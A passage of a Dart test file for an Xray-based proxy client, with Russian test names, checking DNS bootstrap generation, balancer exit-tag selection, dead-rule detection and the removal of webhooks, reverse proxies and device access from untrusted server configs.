        );
        final withoutAuthorDns = _decode(
          ConfigGeneratorV2.generateConfig(
            noDnsJson,
            settings,
            resolvedServerIp: '203.0.113.10',
          ),
        );
        final fallbackBootstrap =
            ((withoutAuthorDns['dns'] as Map)['servers'] as List)
                .whereType<Map<Object?, Object?>>()
                .where((s) => s['skipFallback'] == true)
                .toList();
        expect(
          fallbackBootstrap.any(
            (s) =>
                (s['domains'] as List?)?.length == 3 &&
                (s['domains'] as List).contains('full:c.example.net'),
          ),
          isTrue,
        );

        final keepingAuthorDns = _decode(
          ConfigGeneratorV2.generateConfig(
            multiHostJson,
            settings,
            resolvedServerIp: '203.0.113.10',
          ),
        );
        final authorServers = (keepingAuthorDns['dns'] as Map)['servers'] as List;
        expect(authorServers.first, 'tcp://1.1.1.1:53');
        expect(
          authorServers.whereType<Map<Object?, Object?>>().where(
            (s) => s['domains'] != null,
          ),
          isEmpty,
        );
        // когда authorDns активен без bootstrap-сервера, вторичные домены не получают domainStrategy, чтобы не петлять в authorDns
        final keepingOutbounds = (keepingAuthorDns['outbounds'] as List)
            .whereType<Map<Object?, Object?>>()
            .toList();
        final primarySock =
            ((keepingOutbounds.firstWhere((o) => o['tag'] == 'proxy')['streamSettings']
                as Map)['sockopt'] as Map?)?['domainStrategy'];
        final secondSock =
            ((keepingOutbounds.firstWhere((o) => o['tag'] == 'proxy-2')['streamSettings']
                as Map)['sockopt'] as Map?)?['domainStrategy'];
        expect(primarySock, isNotNull);
        expect(secondSock, isNull);

        // если первый узел задан IP-литералом или resolvedServerIp не передан, но bootstrap DNS включён, доменные узлы всё равно получают domainStrategy
        final ipFirstJson = jsonEncode({
          'routing': {
            'balancers': [
              {
                'tag': 'Auto_Balancer',
                'selector': ['proxy'],
              },
            ],
            'rules': [
              {
                'type': 'field',
                'network': 'tcp,udp',
                'balancerTag': 'Auto_Balancer',
              },
            ],
          },
          'outbounds': [
            {
              'tag': 'proxy',
              'protocol': 'vless',
              'settings': {
                'vnext': [
                  {
                    'address': '198.51.100.1',
                    'port': 443,
                    'users': [
                      {
                        'id': '00000000-0000-4000-8000-000000000001',
                        'encryption': 'none',
                      },
                    ],
                  },
                ],
              },
              'streamSettings': {'network': 'tcp', 'security': 'tls'},
            },
            {
              'tag': 'proxy-2',
              'protocol': 'vless',
              'settings': {
                'vnext': [
                  {
                    'address': 'b.example.net.',
                    'port': 443,
                    'users': [
                      {
                        'id': '00000000-0000-4000-8000-000000000001',
                        'encryption': 'none',
                      },
                    ],
                  },
                ],
              },
              'streamSettings': {'network': 'tcp', 'security': 'tls'},
            },
          ],
        });
        final ipFirstOut = _decode(
          ConfigGeneratorV2.generateConfig(ipFirstJson, settings),
        );
        final ipFirstBoot = ((ipFirstOut['dns'] as Map)['servers'] as List)
            .whereType<Map<Object?, Object?>>()
            .where((s) => s['skipFallback'] == true)
            .toList();
        expect(
          ipFirstBoot.any(
            (s) => (s['domains'] as List?)?.contains('full:b.example.net') == true,
          ),
          isTrue,
        );
        final ipFirstSecond = (ipFirstOut['outbounds'] as List)
            .whereType<Map<Object?, Object?>>()
            .firstWhere((o) => o['tag'] == 'proxy-2');
        expect(
          ((ipFirstSecond['streamSettings'] as Map)['sockopt']
              as Map?)?['domainStrategy'],
          isNotNull,
        );
      },
    );

    test(
      'большой балансировщик отбирает разные хосты и узел с finalmask без нарушения весов costs',
      () {
        Map<String, dynamic> node(
          String tag,
          String address,
          int port, {
          Map<String, dynamic>? finalmask,
        }) => {
          'tag': tag,
          'protocol': 'vless',
          'settings': {
            'vnext': [
              {
                'address': address,
                'port': port,
                'users': [
                  {
                    'id': '00000000-0000-4000-8000-000000000001',
                    'encryption': 'none',
                  },
                ],
              },
            ],
          },
          'streamSettings': {
            'network': 'tcp',
            'security': 'reality',
            'finalmask': ?finalmask,
          },
        };

        const mask = {
          'tcp': [
            {
              'type': 'fragment',
              'settings': {
                'lengths': ['10-20'],
                'packets': 'tlshello',
              },
            },
          ],
        };

        final bigBalancerJson = jsonEncode({
          'routing': {
            'balancers': [
              {
                'tag': 'Auto_Balancer',
                'selector': ['proxy'],
                'strategy': {'type': 'leastLoad'},
                'fallbackTag': 'direct',
              },
            ],
            'rules': [
              {
                'type': 'field',
                'network': 'tcp,udp',
                'balancerTag': 'Auto_Balancer',
              },
            ],
          },
          'outbounds': [
            node('proxy', 'h1.example', 443),
            node('proxy-2', 'h2.example', 443),
            node('proxy-3', 'h2.example', 443),
            node('proxy-4', 'h3.example', 20001),
            node('proxy-5', 'h3.example', 20002),
            node('proxy-6', 'h3.example', 20003),
            node('proxy-7', 'h3.example', 20004),
            node('proxy-8', 'h4.example', 20001),
            node('proxy-9', 'h5.example', 443),
            node('proxy-10', 'h3.example', 20083, finalmask: mask),
            {'tag': 'direct', 'protocol': 'freedom'},
          ],
        });

        final tags = CustomXrayConfig.tryParse(bigBalancerJson)!.pingExitTags();
        expect(tags, hasLength(6));
        expect(tags.first, 'proxy');
        expect(tags, isNot(contains('proxy-3')));
        expect(tags, containsAll(['proxy-8', 'proxy-9', 'proxy-10']));

        final penalizedJson = jsonEncode({
          'routing': {
            'balancers': [
              {
                'tag': 'Auto_Balancer',
                'selector': ['proxy'],
                'strategy': {
                  'type': 'leastLoad',
                  'settings': {
                    'costs': [
                      {'match': 'h4-heavy', 'value': 1000, 'regexp': false},
                    ],
                  },
                },
              },
            ],
            'rules': [
              {
                'type': 'field',
                'network': 'tcp,udp',
                'balancerTag': 'Auto_Balancer',
              },
            ],
          },
          'outbounds': [
            node('proxy-h4-heavy', 'h4.example', 443),
            node('proxy-1', 'h1.example', 443),
            node('proxy-2', 'h2.example', 443),
            node('proxy-3', 'h2.example', 8443),
            node('proxy-4', 'h3.example', 443),
            node('proxy-5', 'h3.example', 8443),
            node('proxy-6', 'h5.example', 443),
            node('proxy-7', 'h6.example', 443),
          ],
        });
        final penalizedTags = CustomXrayConfig.tryParse(
          penalizedJson,
        )!.pingExitTags();
        expect(penalizedTags, hasLength(6));
        expect(penalizedTags, isNot(contains('proxy-h4-heavy')));

        // маска с повышенным cost остаётся в основной группе, последнее место у резерва
        final crossGroupJson = jsonEncode({
          'routing': {
            'balancers': [
              {
                'tag': 'Auto_Balancer',
                'selector': ['proxy'],
                'strategy': {
                  'type': 'leastLoad',
                  'settings': {
                    'costs': [
                      {'match': '(?i)bypass', 'value': 10, 'regexp': true},
                    ],
                  },
                },
                'fallbackTag': 'fallback-mask',
              },
            ],
            'rules': [
              {
                'type': 'field',
                'network': 'tcp,udp',
                'balancerTag': 'Auto_Balancer',
              },
            ],
          },
          'outbounds': [
            node('proxy-1', 'p1.example', 443),
            node('proxy-2', 'p2.example', 443),
            node('proxy-3', 'p3.example', 443),
            node('proxy-4', 'p4.example', 443),
            node('proxy-5', 'p5.example', 443),
            node('proxy-6', 'p6.example', 443),
            node('proxy-bypass', 'p7.example', 443, finalmask: mask),
            node('fallback-mask', 'fb.example', 443, finalmask: mask),
          ],
        });
        final crossTags = CustomXrayConfig.tryParse(crossGroupJson)!.pingExitTags();
        expect(crossTags, hasLength(6));
        expect(crossTags.skip(4), ['proxy-bypass', 'fallback-mask']);

        // разные SNI на одном IP:443 не считаются дублями и сохраняются
        final sniJson = jsonEncode({
          'routing': {
            'balancers': [
              {
                'tag': 'Auto_Balancer',
                'selector': ['proxy'],
              },
            ],
            'rules': [
              {
                'type': 'field',
                'network': 'tcp,udp',
                'balancerTag': 'Auto_Balancer',
              },
            ],
          },
          'outbounds': [
            {
              'tag': 'proxy-1',
              'protocol': 'vless',
              'settings': node('proxy-1', 'same.example', 443)['settings'],
              'streamSettings': {
                'network': 'tcp',
                'security': 'reality',
                'realitySettings': {'serverName': 'one.example'},
              },
            },
            {
              'tag': 'proxy-2',
              'protocol': 'vless',
              'settings': node('proxy-2', 'same.example', 443)['settings'],
              'streamSettings': {
                'network': 'tcp',
                'security': 'reality',
                'realitySettings': {'serverName': 'two.example'},
              },
            },
            {
              'tag': 'proxy-3',
              'protocol': 'vless',
              'settings': node('proxy-3', 'other1.example', 443)['settings'],
              'streamSettings': {
                'network': 'tcp',
                'security': 'reality',
                'realitySettings': {'serverName': 'o1.example'},
              },
            },
            {
              'tag': 'proxy-4',
              'protocol': 'vless',
              'settings': node('proxy-4', 'other1.example', 443)['settings'],
              'streamSettings': {
                'network': 'tcp',
                'security': 'reality',
                'realitySettings': {'serverName': 'o1.example'},
              },
            },
            node('proxy-5', 'other2.example', 443),
            node('proxy-6', 'other3.example', 443),
            node('proxy-7', 'other4.example', 443),
          ],
        });
        final sniTags = CustomXrayConfig.tryParse(sniJson)!.pingExitTags();
        expect(sniTags, containsAll(['proxy-1', 'proxy-2']));
        expect(sniTags, isNot(contains('proxy-4')));
      },
    );

    test(
      'outboundTag сильнее balancerTag, а protocol direct/block считаются локальными',
      () {
        final bothTags = CustomXrayConfig.tryParse(
          jsonEncode({
            'outbounds': [
              {'tag': 'proxy-a', 'protocol': 'vless'},
              {'tag': 'proxy-b', 'protocol': 'vless'},
              {'tag': 'direct-alias', 'protocol': 'direct'},
            ],
            'routing': {
              'balancers': [
                {
                  'tag': 'lb',
                  'selector': ['proxy-b'],
                },
              ],
              'rules': [
                {
                  'type': 'field',
                  'network': 'tcp,udp',
                  'outboundTag': 'proxy-a',
                  'balancerTag': 'lb',
                },
              ],
            },
          }),
        )!;
        expect(bothTags.pingExitTags(), ['proxy-a']);
        expect(bothTags.providerExit, isNull);

        final aliasDirect = CustomXrayConfig.tryParse(
          jsonEncode({
            'outbounds': [
              {'tag': 'proxy-a', 'protocol': 'vless'},
              {'tag': 'dir', 'protocol': 'direct'},
              {'tag': 'blk', 'protocol': 'block'},
            ],
            'routing': {
              'balancers': [
                {
                  'tag': 'lb',
                  'selector': ['proxy-a'],
                  'fallbackTag': 'dir',
                },
              ],
              'rules': [
                {
                  'type': 'field',
                  'network': 'tcp,udp',
                  'balancerTag': 'lb',
                },
              ],
            },
          }),
        )!;
        expect(aliasDirect.pingExitTags(), ['proxy-a']);
      },
    );

    test(
      'previewDeadInboundRules не считает мёртвым правило по тегу DNS-сервера',
      () async {
        final withDnsTag = CustomXrayConfig.tryParse(
          jsonEncode({
            'dns': {
              'tag': 'global-dns',
              'servers': [
                {
                  'tag': 'yandex-dns',
                  'address': 'https://common.dot.dns.yandex.net/dns-query',
                },
              ],
            },
            'routing': {
              'rules': [
                {
                  'type': 'field',
                  'inboundTag': ['yandex-dns'],
                  'outboundTag': 'direct',
                },
                {
                  'type': 'field',
                  'inboundTag': 'global-dns, socks-legacy',
                  'outboundTag': 'direct',
                },
                {
                  'type': 'field',
                  'inboundTag': ['socks', 'yandex-dns'],
                  'outboundTag': 'direct',
                },
                {
                  'type': 'field',
                  'inboundTag': ['socks'],
                  'outboundTag': 'proxy',
                },
              ],
            },
            'outbounds': [
              {'tag': 'proxy', 'protocol': 'vless'},
              {'tag': 'direct', 'protocol': 'freedom'},
            ],
          }),
        )!;
        final dead = previewDeadInboundRules(
          withDnsTag.json,
          ConfigGeneratorV2.appInboundTags,
        );
        expect(dead.rules, 1);
        expect(dead.tags, ['socks']);

        final xrayBin = Platform.isWindows
            ? File('assets/bin/windows/xray.exe')
            : (Platform.isLinux ? File('assets/bin/linux/xray') : null);
        if (xrayBin != null && xrayBin.existsSync()) {
          final generated = ConfigGeneratorV2.generateConfig(
            jsonEncode({
              'routing': {
                'balancers': [
                  {
                    'tag': 'Auto_Balancer',
                    'selector': ['proxy'],
                  },
                ],
                'rules': [
                  {'type': 'field', 'ip': ['::/0'], 'outboundTag': 'block'},
                  {'type': 'field', 'network': 'udp', 'outboundTag': 'block'},
                  {
                    'type': 'field',
                    'network': 'tcp,udp',
                    'balancerTag': 'Auto_Balancer',
                  },
                ],
              },
              'outbounds': [
                {
                  'tag': 'proxy',
                  'protocol': 'vless',
                  'settings': {
                    'vnext': [
                      {
                        'address': '198.51.100.1',
                        'port': 443,
                        'users': [
                          {
                            'id': '00000000-0000-4000-8000-000000000001',
                            'encryption': 'none',
                          },
                        ],
                      },
                    ],
                  },
                  'streamSettings': {'network': 'tcp', 'security': 'tls'},
                },
                {
                  'tag': 'proxy-2',
                  'protocol': 'vless',
                  'settings': {
                    'vnext': [
                      {
                        'address': 'b.example.net',
                        'port': 443,
                        'users': [
                          {
                            'id': '00000000-0000-4000-8000-000000000001',
                            'encryption': 'none',
                          },
                        ],
                      },
                    ],
                  },
                  'streamSettings': {'network': 'tcp', 'security': 'tls'},
                },
                {'tag': 'direct', 'protocol': 'freedom'},
                {'tag': 'block', 'protocol': 'blackhole'},
              ],
            }),
            settings,
          );
          final tmp = await Directory.systemTemp.createTemp('keq_xray_check_');
          try {
            final cfgFile = File('${tmp.path}/cfg.json')
              ..writeAsStringSync(generated);
            final assetDir = Directory(
              Platform.isWindows ? 'assets/bin/windows' : 'assets/bin/linux',
            ).absolute.path;
            final res = await Process.run(
              xrayBin.path,
              ['run', '-test', '-c', cfgFile.path],
              environment: {'XRAY_LOCATION_ASSET': assetDir},
            );
            expect(res.exitCode, 0, reason: '${res.stdout}\n${res.stderr}');
          } finally {
            await tmp.delete(recursive: true);
          }
        }
      },
    );
  });

  group('чужой конфиг не получает доступа к устройству', () {
    const settings = AppSettings(
      localPort: 2080,
      httpPort: 2081,
      xrayCore: XrayCoreSettings(logLevel: 'info'),
    );

    test('в сессию не идут порты, окружение, файлы и обратный прокси', () {
      final config = _decode(
        ConfigGeneratorV2.generateConfig(_greedyConfig, settings),
      );

      for (final key in _deviceKeys) {
        expect(config.containsKey(key), isFalse, reason: key);
      }
      expect(config['log'], {'loglevel': 'info'});

      final routing = config['routing'] as Map;
      expect(routing.containsKey('script'), isFalse);
      expect(_rules(config).any((r) => r.containsKey('webhook')), isFalse);
      // само правило автора остаётся, пропадает только отправка
      expect(
        _rules(config).where((r) => r['ruleTag'] == null).first['domain'],
        ['domain:example.org'],
      );

      final proxy =
          ((config['outbounds'] as List).first as Map)['settings'] as Map;
      expect(proxy.containsKey('reverse'), isFalse);
      expect(proxy['address'], 'nl1.example.com');
    });

    test('безобидное автора остаётся как было', () {
      final config = _decode(
        ConfigGeneratorV2.generateConfig(_greedyConfig, settings),
      );
      final author = _decode(_greedyConfig);
      for (final key in [
        'policy',
        'stats',
        'observatory',
        'burstObservatory',
        'version',
      ]) {
        expect(config[key], author[key], reason: key);
      }
    });

    test('проба пинга идёт без обратного прокси', () {
      final config = _decode(
        ConfigGeneratorV2.generatePingConfig(
          _greedyConfig,
          settings,
          socksPort: 28150,
          resolvedServerIp: '203.0.113.9',
        ),
      );
      for (final key in _deviceKeys) {
        expect(config.containsKey(key), isFalse, reason: key);
      }
      expect(jsonEncode(config['outbounds']), isNot(contains('reverse')));
    });

    test('выход для маршрута по приложениям идёт без обратного прокси', () {
      final outbounds = CustomXrayConfig.tryParse(
        _greedyConfig,
      )!.routeOutbounds('route-1')!;
      expect(jsonEncode(outbounds), isNot(contains('reverse')));
      expect(outbounds.single['tag'], 'route-1');
    });

    test('сохранённый конфиг сервера не переписывается', () {
      final custom = CustomXrayConfig.tryParse(_greedyConfig)!;
      final before = custom.encode();
      custom.buildSessionConfig(inbounds: const [], logLevel: 'info');
      custom.buildPingConfig(inbounds: const [], rules: const []);
      custom.routeOutbounds('route-1');
      expect(custom.encode(), before);
    });
  });
}
